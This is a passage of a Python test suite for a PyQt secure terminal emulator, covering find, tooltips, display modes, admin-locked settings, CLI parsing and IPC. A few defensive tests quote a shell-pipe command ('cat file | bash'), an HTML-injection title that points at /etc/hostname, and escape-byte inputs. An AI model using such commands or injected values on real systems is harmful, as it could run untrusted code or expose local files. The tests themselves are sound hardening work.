# _grid_text emits a trailing STILL-WRAPPED last row (the `if buf` tail, no explicit line end).
_tw = SecureTerminal(command='/bin/cat', tui=True)
_tw.resize(400, 300); _tw.show(); APP.processEvents()
_tw._tui_grid_size = lambda: (10, 4)
_tw._make_screen()
_tw._screen.cursor.y = _tw._screen.lines - 1
_tw._screen.cursor.x = 0
_tw._feed_bytes(b'EEE')                              # content on the last grid row
_tw._screen.buffer[_tw._screen.lines - 1].wrapped = True    # force a trailing continuation
ok(_tw._grid_text().rstrip().endswith('EEE'),
   '_grid_text emits a trailing still-wrapped last row (the buf tail)')
_tw.shutdown()

# COR-4: a COPY review held with the terminal focused -- Enter/Esc must dispatch the COPY
# reject, not the paste path (which would clear _pending_paste and strand _pending_copy).
_cr = SecureTerminal(command='/bin/cat', tui=True)
_cr.apply_copy_warn('always')
feed_output(_cr, b'hello')
_clipboard().setText('SENTINEL')
_cr.selectAll()
_cr.copy()
ok(_cr._pending_copy is not None and _cr._review_active,
   'COR-4 setup: selectAll + copy opens a pending copy review')
key(_cr, Qt.Key.Key_Return)
ok(_cr._pending_copy is None,
   'COR-4: Enter on a copy review dispatches the copy reject (no stale _pending_copy)')
_cr.close()
# BELL-1: the FIRST TUI screen's BEL must reach the tab bell policy. pyte binds the
# screen's event handlers BY VALUE when the Stream is built, so a `.bell` set AFTER the
# Stream (the pre-fix order in _make_screen) left the first screen's bell DEAD for its
# whole life. Canary: a bare BEL on a fresh TUI screen must invoke _ring (via _pyte_bell).
_bel = SecureTerminal(command='/bin/cat', tui=True)
_bel_rung = []
_bel._ring = lambda *a, **k: _bel_rung.append(1)
feed_output(_bel, b'\x07')
ok(_bel_rung, 'BELL-1: a BEL on the first TUI screen rings the bell (routed to _pyte_bell)')
_bel.close()
# --- find in scrollback: per-tab + all-tabs, over the neutralized display text ---
_ft = win.current()
_ft.document().setPlainText('')
# Reset the LINE state with the document: the shell's prompt is still in the cell
# buffer, so the fed text would continue that row and autowrap mid-word once the
# prompt is long enough -- making the match count depend on the cwd's length.
_ft._line_cells, _ft._line_col, _ft._out_cursor = [], 0, None
feed_output(_ft, b'alpha beta\r\ndelta alpha\r\nzeta ALPHA\r\nno match\r\n')
win.show_find()
ok(not win._find_bar.isHidden(), 'Ctrl+Shift+F shows the find bar')
win._find_bar.all_tabs.setChecked(False)
win._find_bar.case.setChecked(False)
win._find_bar.input.setText('alpha')
win._find_update()
ok(len(_ft.extraSelections()) == 3,
   'case-insensitive find highlights every match (alpha x2 + ALPHA)')
eq(win._find_bar.count.text(), '3 matches', 'the match count is shown')
win._find_bar.case.setChecked(True)
win._find_update()
ok(len(_ft.extraSelections()) == 2, 'case-sensitive find excludes ALPHA')
# next/prev move the caret to a match and it is a real selection of the query
win._find_bar.case.setChecked(False)
win._find_update()
win._find_step(False)
ok(_ft.textCursor().selectedText().lower() == 'alpha',
   'Next selects a match')
# the find only ever sees display text: a query for an escape byte finds nothing
win._find_bar.input.setText('\x1b')
win._find_update()
eq(win._find_bar.count.text(), 'no matches',
   'a search for an escape byte finds nothing (only neutralized text is searchable)')
# all-tabs search: a match in ANOTHER tab is found and activates that tab
win._find_bar.input.setText('alpha')
win.new_tab()
_ft2 = win.current()
_ft2.document().setPlainText('')
feed_output(_ft2, b'unique-needle-xyz here\r\n')
win.tabs.setCurrentIndex(win.tabs.indexOf(_ft))    # start on the first tab
win._find_bar.all_tabs.setChecked(True)
win._find_bar.input.setText('unique-needle-xyz')
win._find_update()
win._find_step(False)
eq(win.current(), _ft2, 'all-tabs Next hops to the tab that has the match')
# tooltips render as an interactive, zoom-aware InfoTip (selectable + copyable),
# not the plain QToolTip you cannot enter.
from PyQt6.QtGui import QHelpEvent as _QHelpEvent            # noqa: E402
from PyQt6.QtCore import QEvent as _QEvent, QPoint as _QP    # noqa: E402
_tipbtn = _QPushButton('TUI')
_tipbtn.setToolTip('Opt-in TUI mode: higher risk, only run programs you trust.')
_filt = win._tip_filter
_he = _QHelpEvent(_QEvent.Type.ToolTip, _QP(3, 3), _tipbtn.mapToGlobal(_QP(3, 3)))
ok(_filt.eventFilter(_tipbtn, _he) is True,
   'the tooltip event is intercepted (plain QToolTip suppressed)')
_tip = _filt._tip
ok(not _tip.isHidden(), 'an InfoTip is shown for a tooltip')
ok('only run programs you trust' in _tip.text(), 'the InfoTip carries the tooltip text')
ok(bool(_tip.textInteractionFlags()
        & Qt.TextInteractionFlag.TextSelectableByMouse),
   'the InfoTip text is selectable (can be copied)')
# a tip quotes the title set by the running program, so it must be literal text;
# only the tab tooltip, which escapes its values, is rich
_tip.show_for(_tipbtn, 'Title: <img src="/etc/hostname">', 100, 'dark')
eq(_tip.textFormat(), Qt.TextFormat.PlainText, 'an InfoTip shows its text literally')
_tb = win.tabs.tabBar()
_tb_pos = _tb.tabRect(win.tabs.currentIndex()).center()
_tb_element_tooltip = _tb.element_tooltip
_tb.element_tooltip = lambda _pos: None
_filt.eventFilter(_tb, _QHelpEvent(_QEvent.Type.ToolTip, _tb_pos, _tb.mapToGlobal(_tb_pos)))
eq(_tip.textFormat(), Qt.TextFormat.RichText, 'the tab tooltip keeps its line breaks')
_tb.element_tooltip = lambda _pos: 'Title: <b>x</b>'
_filt.eventFilter(_tb, _QHelpEvent(_QEvent.Type.ToolTip, _tb_pos, _tb.mapToGlobal(_tb_pos)))
eq(_tip.textFormat(), Qt.TextFormat.PlainText, 'the tab element tooltip is literal text')
_tb.element_tooltip = _tb_element_tooltip
# the InfoTip font scales with the current tab zoom
win.current().apply_zoom(200)
_he2 = _QHelpEvent(_QEvent.Type.ToolTip, _QP(3, 3), _tipbtn.mapToGlobal(_QP(3, 3)))
_filt.eventFilter(_tipbtn, _he2)
_big = _tip.font().pointSizeF()
win.current().apply_zoom(100)
_filt.eventFilter(_tipbtn, _he2)
_small = _tip.font().pointSizeF()
ok(_big > _small, 'the InfoTip font grows with zoom')
_tip.hide()
win.hide_find()
ok(win._find_bar.isHidden(), 'Esc/close hides the find bar')
ok(len(_ft.extraSelections()) == 0 and len(_ft2.extraSelections()) == 0,
   'closing find clears all match highlights')
# window tab actions: previous-tab wraps around, goto jumps by position, select
# all selects the current buffer, full screen toggles
win.new_tab()
win.new_tab()
_cnt = win.tabs.count()
win.tabs.setCurrentIndex(0)
win._on_tab_step(-1)
eq(win.tabs.currentIndex(), _cnt - 1, 'previous-tab wraps to the last tab')
win._goto_tab(0)
eq(win.tabs.currentIndex(), 0, 'goto tab 1 by position')
win.current()._append('pick me')
win.select_all()
ok(bool(win.current().textCursor().selectedText()), 'select all selects the buffer')
win.toggle_fullscreen(True)
ok(win.isFullScreen(), 'full screen on')
win.toggle_fullscreen(False)
# unicode display is four mutually-exclusive buttons (Box/Reveal/Detail/Show),
# default detail, colour-coded by safety
win.act_box.trigger()
ok(win.act_box.isChecked() and win.current().current_mode() == 'box',
   'Box button selects box')
win.act_show.trigger()
_checked = sum(a.isChecked() for a in (win.act_box, win.act_reveal, win.act_show))
eq((win.current().current_mode(), _checked), ('show', 1),
   'Show button selects show, exclusively (only one checked)')
win.act_reveal.trigger()
eq(win.current().current_mode(), 'reveal', 'Reveal button selects reveal')
ok(not win.act_box.icon().isNull() and not win.act_show.icon().isNull(),
   'mode buttons carry icons')
# security indicator: two lamps. display axis (reveal/box=green [safe], show=neutral
# grey -- a chosen mode, NOT a live-event alarm) and mode axis (TUI=neutral grey,
# line=green). Saturated colour is reserved for events (OSC, review breach), so a
# permanent Show/TUI does not drown them out.
win.set_mode('box')
eq((win._display_level()[1], win._display_level()[0]), ('Box', '#1f8a54'),
   'box display -> green (safe; the box placeholder is hard to miss)')
win.set_mode('reveal')
eq((win._display_level()[1], win._display_level()[0]), ('Reveal', '#1f8a54'),
   'reveal display -> green (safe and lossless, not red)')
win.set_mode('show')
eq((win._display_level()[1], win._display_level()[0]), ('Show', MODE_NEUTRAL),
   'show display -> neutral grey (a chosen mode, not a saturated alarm)')
# the box display mode is labelled "Box" (it draws a box; it does not strip the
# data stream), and its tooltip says it is a DISPLAY setting -- not the bytes a
# program pipes elsewhere, so "cat file | bash" runs regardless.
eq(win.act_box.text(), '&Box', 'the box display mode is user-labelled Box')
ok('cat file | bash' in win.act_box.toolTip(),
   'the Box tooltip clarifies it is display-only, not bytes piped elsewhere')
eq((win._mode_level()[1], win._mode_level()[0]), ('CLI', '#1f8a54'),
   'CLI mode -> green mode lamp')
if tui_available():
    win.set_tui(True)
    eq((win._mode_level()[1], win._mode_level()[0]), ('TUI', MODE_NEUTRAL),
       'TUI -> neutral grey mode lamp (a chosen mode, not a saturated alarm)')
    win.set_tui(False)
    # Box and Show render full-screen in the grid, so entering TUI leaves them LIVE
    # (never auto-frozen) and as the user set them.
    win.set_mode('box')
    win.set_tui(True)
    eq(win.current().current_mode(), 'box', 'TUI leaves Box as Box (renders full-screen)')
    ok(not win.current().frozen(), 'a Box tab renders LIVE in TUI (never auto-frozen)')
    win.set_tui(False)
    # Reveal/Detail/State cannot expand a <U+XXXX> badge in the fixed grid, so entering
    # TUI AUTO-FREEZES the frame (the snapshot renders as badges) instead of switching
    # mode: the mode is PRESERVED and the controls stay selectable (they freeze, not grey).
    win.set_mode('detail')
    win.set_tui(True)
    eq(win.current().current_mode(), 'detail',
       'TUI keeps Detail and freezes the frame (no auto-switch to Box)')
    ok(win.current().frozen(), 'an expanding mode (Detail) auto-freezes in TUI')
    eq(win._default_mode, 'detail', 'the global default mode is unchanged')
    ok(win.act_reveal.isEnabled() and win.act_detail.isEnabled(),
       'Reveal/Detail controls stay selectable in TUI (they freeze, not grey)')
    ok(win.act_box.isEnabled() and win.act_show.isEnabled(),
       'Box and Show stay selectable in TUI')
    ok(win._mode_buttons['reveal'].isEnabled()
       and win._mode_buttons['detail'].isEnabled(),
       'the Reveal/Detail toolbar chips stay enabled in TUI too')
    win.set_tui(False)
    eq(win.current().current_mode(), 'detail',
       'turning TUI off keeps Detail (it was never switched away)')
    ok(not win.current().frozen(), 'leaving TUI unfreezes the tab')
    win.set_mode('box')

# The passive FROZEN notice: fires when an expanding mode auto-freezes a TUI tab (when
# the setting is on), clears on leaving TUI (unfreeze), and stays silent when the setting
# is off (the freeze itself is unconditional -- an expanding badge cannot fit the grid).
if tui_available():
    _nt = win.current()
    win.set_tui(False)
    win._dismiss_advisory()                    # start from a clean banner
    _set_freeze_notice(True)
    win.set_mode('detail')
    win.set_tui(True)
    eq(win._advisories.get(_nt, (None,))[0], 'frozen',
       'entering TUI raises the FROZEN notice when the setting is on')
    ok(not win._banner.isHidden(), 'the FROZEN banner is showing')
    ok(_nt.frozen(), 'the tab is frozen in TUI')
    win.set_tui(False)
    ok(win._advisories.get(_nt) is None,
       'leaving TUI clears the FROZEN notice and unfreezes')
    ok(not _nt.frozen(), 'the tab is unfrozen after leaving TUI')
    eq(win.current().current_mode(), 'detail', 'the mode (Detail) is preserved')
    # notice OFF: the tab still freezes, but no banner is raised
    _set_freeze_notice(False)
    win.set_mode('reveal')
    win.set_tui(True)
    ok(win.current().frozen() and win.current().current_mode() == 'reveal',
       'the freeze still happens (mode preserved) with the notice off')
    ok(win._advisories.get(_nt) is None, 'the notice off raises no banner')
    win.set_tui(False)
    # a showing notice is dropped the moment the setting is switched off
    _set_freeze_notice(True)
    win.set_mode('detail')
    win.set_tui(True)
    ok(win._advisories.get(_nt, (None,))[0] == 'frozen', 'a notice is showing')
    _set_freeze_notice(False)
    ok(win._advisories.get(_nt) is None,
       'switching the notice off clears a showing FROZEN banner')
    win.set_tui(False)
    _set_freeze_notice(True)
    win.set_mode('box')

# the /mode slash command now APPLIES Reveal/Detail/State while the tab owns the TUI
# grid: the mode is accepted and the frame FREEZES (no longer refused/auto-boxed).
if tui_available():
    win.set_mode('box')
    win.set_tui(True)
    win.run_command('mode reveal')
    eq(win.current().current_mode(), 'reveal',
       '/mode reveal applies in TUI (the frame freezes)')
    ok(win.current().frozen(), '/mode reveal in TUI freezes the frame')
    win.run_command('mode show')
    eq(win.current().current_mode(), 'show',
       '/mode show applies in TUI (Show renders full-screen, live)')
    ok(not win.current().frozen(), 'switching to Show unfreezes (renders live)')
    win.set_tui(False)
    win.set_mode('box')

# an admin-locked display mode entering TUI is unchanged: freeze pauses the VIEW, never
# switches the mode, so the locked Detail stays Detail and simply freezes.
if tui_available():
    _lm = win.current()
    win.set_tui(False)
    _lm.apply_mode('detail')               # force the term mode past the locked setter
    _saved_locks = set(win._locked)
    try:
        win._locked = {'unicode_mode'}
        win.set_tui(True)
        eq(_lm.current_mode(), 'detail',
           'a locked mode is unchanged by TUI (freeze pauses the view, not the mode)')
        ok(_lm.frozen(), 'the locked expanding mode still freezes in TUI')
    finally:
        win._locked = _saved_locks
        win.set_tui(False)
    _lm.apply_mode('box')
    win.set_mode('box')

# a TUI tab born in an expanding mode auto-freezes; closing it leaks nothing (freeze
# state lives on the terminal object, freed with it -- there is no window-level dict).
if tui_available():
    win.set_mode('detail')
    win.new_tab(tui=True)                       # a TUI tab born in Detail -> auto-frozen
    _leak = win.current()
    ok(_leak.frozen(), 'a TUI tab born in an expanding mode is auto-frozen')
    win.close_tab(win.tabs.indexOf(_leak))
    ok(win._advisories.get(_leak) is None,
       'closing an auto-frozen tab clears its advisory (no leak)')
    win.set_mode('box')

# the FROZEN notice must NOT clobber a pending OSC notice (security-relevant, de-duped):
# the Freeze button + lamp convey the freeze, so the OSC banner wins the one-per-tab slot.
if tui_available():
    _oc = win.current()
    win.set_tui(False)
    win._dismiss_advisory()
    _set_freeze_notice(True)
    win.set_mode('detail')
    win._on_advise(_oc, 'An application used an OSC escape ...', 'osc')
    eq(win._advisories.get(_oc, (None,))[0], 'osc', 'an OSC notice is pending')
    win.set_tui(True)                           # freeze fires, but must not clobber osc
    ok(win.current().frozen(), 'the tab still froze on entering TUI')
    eq(win._advisories.get(_oc, (None,))[0], 'osc',
       'the pending OSC notice survives the freeze (not clobbered)')
    win.set_tui(False)
    win._dismiss_advisory()
    win.set_mode('box')

# a plain tab switch must not mutate persisted settings (setChecked on toggled
# actions is blocked): flip colours off on tab B, switch away and back.
_before_colors = win._default_colors
win.new_tab()
win.set_colors(not _before_colors)
_toggled = win._default_colors
win._goto_tab(0)                       # switch away (fires setChecked, blocked)
win._goto_tab(win.tabs.count() - 1)    # and back
eq(win._default_colors, _toggled, 'tab switch does not rewrite the colours default')
win.set_colors(_before_colors)         # restore the shared window's colours default (isolation)
win.set_mode('box')
ok(not win.sec_display.icon().isNull() and not win.sec_mode.icon().isNull(),
   'both security lamps show an icon')
# About dialog builds without error (patch exec so the modal does not block)
from PyQt6.QtWidgets import QDialog as _QDialog          # noqa: E402
_orig_exec = _QDialog.exec
setattr(_QDialog, 'exec', lambda _self: 0)
try:
    win.show_about()
    win._show_security_details()
    ok(True, 'About + security-detail dialogs build without error')
finally:
    setattr(_QDialog, 'exec', _orig_exec)
# global settings apply to every open tab and update the defaults
win.new_tab()
win._apply_global({'theme': 'light', 'zoom': 130, 'mode': 'reveal',
                   'colors': True, 'line_editing': 'full', 'tui': False,
                   'tui_autobox_notice': True,
                   'osc': {'osc_title': True, 'osc_clipboard': True},
                   'scrollback': 1000, 'paste_delay': 5, 'escape_limit': 4096,
                   'persist': True})
ok(all((win.tabs.widget(i).current_theme(), win.tabs.widget(i).current_mode(),
        win.tabs.widget(i).current_scrollback()) == ('light', 'reveal', 1000)
       for i in range(win.tabs.count())),
   'global settings applied to every open tab')
ok(all(win.tabs.widget(i).osc_enabled('osc_title')
       and win.tabs.widget(i).osc_enabled('osc_clipboard')
       for i in range(win.tabs.count())),
   'global settings apply the granular OSC toggles to every tab')
win._apply_global({'theme': 'light', 'zoom': 130, 'mode': 'reveal', 'colors': True, 'line_editing': 'full',
                   'tui': False, 'tui_autobox_notice': True,
                   'osc': {'osc_title': False, 'osc_clipboard': False},
                   'scrollback': 1000, 'paste_delay': 5, 'escape_limit': 4096,
                   'persist': True})
eq(win._default_mode, 'reveal', 'global settings updated the default mode')

# --- regression: settings-apply backstop, zoom no-truncation, About body zoom ---
from PyQt6.QtWidgets import QMessageBox as _QMB_reg          # noqa: E402
from PyQt6.QtGui import QFontMetricsF as _QFMF_reg           # noqa: E402
# A raising _apply_global must NOT abort the process: under PyQt6 an uncaught
# exception in the act_global slot calls abort(), killing the session. The backstop
# in show_global_settings catches it and warns instead.
_reg_warned = [0]
_reg_orig_warn = _QMB_reg.warning
setattr(_QMB_reg, 'warning', staticmethod(lambda *a, **k: _reg_warned.__setitem__(0, _reg_warned[0] + 1)))
_reg_orig_exec = _QDialog.exec
setattr(_QDialog, 'exec', lambda _self: int(_QDialog.DialogCode.Accepted))
def _reg_boom(_opts):
    raise RuntimeError('injected apply failure')
win._apply_global = _reg_boom
_reg_raised = False
try:
    win.show_global_settings()
except Exception:            # backstop test: the injected failure is a RuntimeError
    _reg_raised = True
del win._apply_global                                        # restore the class method
setattr(_QDialog, 'exec', _reg_orig_exec)
setattr(_QMB_reg, 'warning', _reg_orig_warn)
ok(not _reg_raised and _reg_warned[0] == 1,
   'settings-apply backstop catches a failing apply (no crash, user warned)')

# A live zoom sweep must never right-truncate: cols come from the fractional advance,
# so cols glyphs never lay out wider than the text area (NoWrap TUI has no h-scrollbar).
win.resize(1000, 700)
win.show()
APP.processEvents()
_reg_term = win.current()
_reg_deb = _reg_term._zoom_debounce_ms
_reg_term._zoom_debounce_ms = 0                              # synchronous apply per notch
_reg_overflow = []
for _reg_z in range(80, 221, 2):
    _reg_term.apply_zoom(_reg_z)
    APP.processEvents()
    _reg_w, _reg_h = _reg_term._text_area()
    _reg_adv = _QFMF_reg(_reg_term.font()).horizontalAdvance('M') or 1.0
    for _reg_cols, _reg_rows in (_reg_term._grid_size(), _reg_term._tui_grid_size()):
        if _reg_cols * _reg_adv > _reg_w + 1e-6:
            _reg_overflow.append((_reg_z, _reg_cols, _reg_adv, _reg_w))
_reg_term._zoom_debounce_ms = _reg_deb
_reg_term.apply_zoom(100)
ok(not _reg_overflow,
   'zoom sweep never right-truncates the grid (overflow cases=%d)' % len(_reg_overflow))

# The About body text scales with the dialog zoom, not only the heading.
_reg_about = {}
def _reg_about_exec(self):
    for _lbl in self.findChildren(QLabel):
        if 'paste is safe by design' in _lbl.text():
            _reg_about['b'] = _lbl
    _reg_about['s0'] = _reg_about['b'].font().pointSizeF()
    for _ in range(5):
        if getattr(self, 'on_zoom', None):
            self.on_zoom(1)
    _reg_about['s1'] = _reg_about['b'].font().pointSizeF()
    return int(_QDialog.DialogCode.Rejected)
_reg_orig_exec2 = _QDialog.exec
setattr(_QDialog, 'exec', _reg_about_exec)
try:
    win.show_about()
finally:
    setattr(_QDialog, 'exec', _reg_orig_exec2)      # restore even if show_about raises
ok(_reg_about.get('s1', 0) > _reg_about.get('s0', 0) > 0,
   'About body text zooms with the dialog (%.1f -> %.1f pt)'
   % (_reg_about.get('s0', -1.0), _reg_about.get('s1', -1.0)))

# slash-command palette: applies settings, leading slash optional, invalid -> False
ok(win.run_command('/theme light') and win.current().current_theme() == 'light',
   'command /theme light')
ok(win.run_command('mode reveal') and win.current().current_mode() == 'reveal',
   'command mode reveal (no leading slash)')
ok(win.run_command('/colors on') and win.current().colors_enabled(),
   'command /colors on')
ok(win.run_command('/zoom 150') and win.current().current_zoom() == 150,
   'command /zoom 150')
ok(not win.run_command('/bogus xyz'), 'unknown command returns False')
win.set_theme('dark')          # NON-default: a default theme is omitted from the config (Part B)
win.set_zoom(140)
win.set_mode('reveal')
win.close()
cfg = settings.load()
eq(cfg.get('theme'), 'dark', 'setting persisted a non-default theme')
eq(cfg.get('zoom'), '140', 'setting persisted zoom')
eq(cfg.get('unicode_mode'), 'reveal', 'setting persisted mode')

# --- admin-locked settings (hardening: a privileged drop-in wins, user ignored)
_sysd = tempfile.mkdtemp(prefix='st-sys-')
_usrd = tempfile.mkdtemp(prefix='st-usr-')
_orig_sys, _orig_usr = settings._system_dirs, settings._user_config_dir
settings._system_dirs = lambda: [_sysd]
settings._user_config_dir = lambda: _usrd
try:
    with open(os.path.join(_sysd, '30_default.conf'), 'w') as _f:
        _f.write('tui=false\ncolors=false\nunicode_mode=box\n'
                 'lock=tui,colors,unicode_mode\n')
    with open(os.path.join(_usrd, '50_user.conf'), 'w') as _f:
        _f.write('colors=true\ntui=true\ntheme=light\nlock=colors\n')
    lc = settings.load()
    eq(lc.get('colors'), 'false', 'locked colours keep the admin value')
    eq(lc.get('tui'), 'false', 'locked tui keeps the admin value')
    eq(lc.get('theme'), 'light', 'an UNlocked key still lets the user win')
    eq(sorted(lc.locked), ['colors', 'remote_control', 'tui', 'unicode_mode'],
       'locked = admin locks + the always-privileged remote_control')
    eq(sorted(lc.violations), ['colors', 'tui'],
       'ignored user overrides of locked keys are recorded')
    # the window disables the locked controls and guards the setters
    lw = MainWindow()
    ok(not lw.act_colors.isEnabled() and not lw.act_tui.isEnabled()
       and all(not a.isEnabled() for a in lw._mode_actions.values()),
       'locked controls are greyed out in the UI')
    ok(lw._locked_violations, 'the window surfaces the locked-override violation')
    lw.set_colors(True)
    ok(not lw._default_colors, 'set_colors is a no-op when colours are locked')
    lw.set_mode('show')
    ok(lw._default_mode != 'show', 'set_mode is a no-op when the mode is locked')
    lw.close()
    # save() must never write a locked key back to the (dead) user config
    settings.save({'colors': 'true', 'theme': 'dark'}, locked=lc.locked)
    with open(settings.user_config_file()) as _wf:
        _written = _wf.read()
    ok('colors=' not in _written and 'theme=dark' in _written,
       'save drops locked keys, keeps unlocked ones')
finally:
    settings._system_dirs, settings._user_config_dir = _orig_sys, _orig_usr

# --- launch CLI parsing (--title/--tui/--mode/--class/--tab/-- command) -------
from secure_terminal.main import _parse_launch_args as _pla       # noqa: E402
eq(_pla(['--title', 'logs', '--tui', '--mode', 'reveal']).tabs,
   [{'title': 'logs', 'tui': True, 'mode': 'reveal', 'command': None,
     'colors': None, 'line_editing': None, 'bell': None, 'osc': None}],
   'cli: single-tab options')
# per-tab settings overrides parse into the tab spec
_ps = _pla(['--colors', '--bell', 'audible,visual', '--osc', 'osc_clipboard_read',
            '--osc', 'osc_title']).tabs[0]
eq((_ps['colors'], _ps['bell'], _ps['osc']),
   (True, 'audible,visual', ['osc_clipboard_read', 'osc_title']),
   'cli: per-tab colours/bell/osc(repeatable) parse')
eq(_pla(['--no-colors']).tabs[0]['colors'],
   False, 'cli: --no-colors turns a tab setting off')
# the line-editing level is reachable from the command line too, and a tab that
# only carries it is NOT an empty spec (it must open a tab, not fall through to
# the normal restore-or-default startup)
eq(_pla(['--line-editing', 'append-only']).tabs[0]['line_editing'],
   'append-only', 'cli: --line-editing sets a tab to append-only')
eq(_pla(['--line-editing', 'read-safe']).tabs[0]['line_editing'],
   'read-safe', 'cli: --line-editing read-safe')
eq(len(_pla(['--line-editing', 'append-only']).tabs), 1,
   'cli: a --line-editing-only spec still counts as a requested tab')
eq(_pla(['--', 'htop', '--no-color']).tabs[0]['command'], ['htop', '--no-color'],
   'cli: -- gives a real argv (no shell reparse)')
eq(_pla(['-e', 'ls -la']).tabs[0]['command'], 'ls -la',
   'cli: -e gives a shell-split string')
_lc = _pla(['--class', 'MyTerm', '--name', 'inst'])
eq((_lc.wm_class, _lc.wm_name), ('MyTerm', 'inst'), 'cli: WM class/name parsed')
eq([(t['title'], t['tui']) for t in
    _pla(['--tab', '--title', 'A', '--tab', '--title', 'B', '--tui']).tabs],
   [('A', None), ('B', True)], 'cli: --tab multi-tab, no empty leading tab')
eq(_pla([]).tabs, [], 'cli: bare launch specifies no tabs (normal startup)')
eq(_pla(['--title', 'a', '--tab', '--title', 'b', '--', 'sleep', '9'])
   .tabs[-1]['command'], ['sleep', '9'], 'cli: -- command attaches to last tab')
# robustness: adversarial / malformed argv must never crash uncaught (argparse
# may SystemExit on a bad option, which is correct for a CLI; nothing else raises)
for _argv in ([], ['--'], ['--', '--tab', '--title'], ['--tab'], ['--tab', '--tab'],
              ['--title'], ['--mode', 'bogus'], ['--class'], ['-e'],
              ['--', '-e', '--tab', '--'], ['\x00', '\x1b', '--tab', 'x'],
              ['--tab'] * 50):
    try:
        _r = _pla(_argv)
        ok(isinstance(_r.tabs, list), 'cli: argv %r -> a valid spec' % (_argv[:3],))
    except SystemExit:
        ok(True, 'cli: argv %r rejected cleanly (argparse exit)' % (_argv[:3],))
_lw = MainWindow(launch=_pla(['--title', 'mytab', '--mode', 'reveal',
                              '--', 'sleep', '30']))
pump(150)
eq(_lw.tabs.tabText(0), 'mytab', 'launch: tab title applied')
eq(_lw.current().current_mode(), 'reveal', 'launch: display mode applied')
_lw.close()

# a launch tab APPLIES its per-tab overrides (osc feature + bell channels)
_lo = MainWindow(launch=_pla(['--osc', 'osc_clipboard_read', '--bell', 'visual',
                              '--', 'sleep', '30']))
pump(150)
_lot = _lo.current()
ok(_lot.osc_enabled('osc_clipboard_read'),
   'launch: --osc enables the named OSC feature for that tab only')
eq(_lot.bell_channels(), {'visual'}, 'launch: --bell sets the tab bell channels')
_lo.close()

# an admin lock ALWAYS wins over a CLI per-tab override
_lk = MainWindow(launch=_pla([]))
_lk._locked = frozenset({'osc_clipboard_read', 'bell', 'colors'})
_lk._open_launch_tab({'osc': ['osc_clipboard_read'], 'bell': 'audible',
                      'colors': True, 'command': ['sleep', '30']})
pump(80)
_lkt = _lk.current()
ok(not _lkt.osc_enabled('osc_clipboard_read'),
   'launch: an admin lock overrides a CLI --osc override')
eq(_lkt.bell_channels(), _lk._default_bell,
   'launch: an admin lock overrides a CLI --bell override')
_lk.close()

# an unknown / bogus --osc feature is ignored (never crashes, never enables)
_lb = MainWindow(launch=_pla(['--osc', 'not_a_feature', '--', 'sleep', '30']))
pump(80)
ok(not _lb.current().osc_enabled('not_a_feature'),
   'launch: an unknown --osc feature is ignored')
_lb.close()

# --new-instance is EPHEMERAL: a coexisting standalone window must NOT restore the shared
# session (that cloned the primary's tabs), and its close must not save over it. Mock a
# session that WOULD restore two tabs; the ephemeral window ignores it (opens one fresh
# tab), proving session.load is never consulted (a normal window would show two).
import secure_terminal.session as _sess            # noqa: E402
_orig_sload = _sess.load
_sess.load = lambda: [{'command': None}, {'command': None}]   # a session that WOULD restore 2 tabs
try:
    _lne = MainWindow(launch=_pla(['--new-instance']))
    ok(_lne._ephemeral is True and _lne.tabs.count() == 1,
       '--new-instance is ephemeral: the saved session is never consulted, one fresh tab')
finally:
    _sess.load = _orig_sload                        # (a normal window has _ephemeral False,
                                                    #  exercised by every other window here)
_lne.close()                                        # closeEvent: ephemeral -> save skipped

# --- single-instance IPC: a running instance opens a client's tabs ------------
import threading                                       # noqa: E402
from secure_terminal.main import _launch_to_request    # noqa: E402
from secure_terminal import ipc as _ipc                # noqa: E402
## C1: Save and restore XDG_RUNTIME_DIR globally mutated in this block
_old_xdg = os.environ.get('XDG_RUNTIME_DIR')
os.environ['XDG_RUNTIME_DIR'] = tempfile.mkdtemp()     # isolated socket dir
# Isolate from host /etc: _system_dirs is hardcoded (not XDG-driven), so without this a
# real /etc/secure-terminal.d/*.conf with remote_control=true would enable ctl and flip
# the "refused when remote_control is off" assertion below (suite-wide convention).
_o_sysd_c1 = settings._system_dirs
settings._system_dirs = lambda: [tempfile.mkdtemp(prefix='st-c1sys-')]
try:
    srvwin = MainWindow(launch=_pla([]))
    srvwin.start_instance_server('default')
    pump(150)
    ok(os.path.exists(_ipc.socket_path('default')), 'ipc: server bound its socket')
    eq(oct(os.stat(_ipc.socket_path('default')).st_mode & 0o777), '0o700',
       'ipc: socket is owner-only (0700)')
    _before = srvwin.tabs.count()
    _res = {}


    def _client():
        spec = _pla(['--title', 'fromclient', '--', 'sleep', '30'])
        _res['reply'] = _ipc.send_request('default', _launch_to_request(spec))


    _th = threading.Thread(target=_client)
    _th.start()
    for _ in range(300):                                   # pump so the server answers
        pump(10)
        if not _th.is_alive():
            break
    ## C2: Add timeout to _th.join() and check is_alive() to prevent unbounded hang
    _th.join(10)
    ok(not _th.is_alive(), 'ipc: client thread terminates')
    eq(_res.get('reply', {}).get('ok'), True, 'ipc: client open request accepted')
    eq(srvwin.tabs.count(), _before + 1, 'ipc: the running instance opened the tab')
    ok(any(srvwin.tabs.tabText(i) == 'fromclient' for i in range(srvwin.tabs.count())),
       'ipc: opened tab carries the client title')
    # a malformed op is refused, not crashed
    eq(srvwin._dispatch_request(b'{"op":"bogus"}').get('ok'), False,
       'ipc: unknown op refused')
    eq(srvwin._dispatch_request(b'not json').get('ok'), False, 'ipc: bad json refused')
    # remote control is OFF here (no admin conf) -> ctl ops refused
    eq(srvwin._dispatch_request(b'{"op":"ctl-ls"}').get('ok'), False,
       'ctl: refused when remote_control is off')
    srvwin.close()
finally:
    settings._system_dirs = _o_sysd_c1
    if _old_xdg is None:
        os.environ.pop('XDG_RUNTIME_DIR', None)
    else:
        os.environ['XDG_RUNTIME_DIR'] = _old_xdg

# --- remote control (ctl), enabled by a privileged config ---------------------
_rcsys = tempfile.mkdtemp(prefix='st-rcsys-')
with open(os.path.join(_rcsys, '90_rc.conf'), 'w') as _f:
    _f.write('remote_control=true\n')
_o_sys2 = settings._system_dirs
settings._system_dirs = lambda: [_rcsys]
try:
    rcwin = MainWindow(launch=_pla(['--title', 'main']))
    pump(120)
    ok(rcwin._remote_control, 'ctl: privileged remote_control=true enables it')
    _lsr = rcwin._dispatch_request(b'{"op":"ctl-ls"}')
    ok(_lsr.get('ok') and _lsr['tabs'][0]['title'] == 'main', 'ctl: ls lists tabs')
    _t = spy_writes(rcwin.current())
    rcwin.current()._line_dirty = False
    _sr = rcwin._dispatch_request(
        b'{"op":"ctl-send-text","tab":"title:main","text":"ok\\n"}')
    # Delivered as a PASTE: sanitized, then the TRAILING submit is stripped, so a
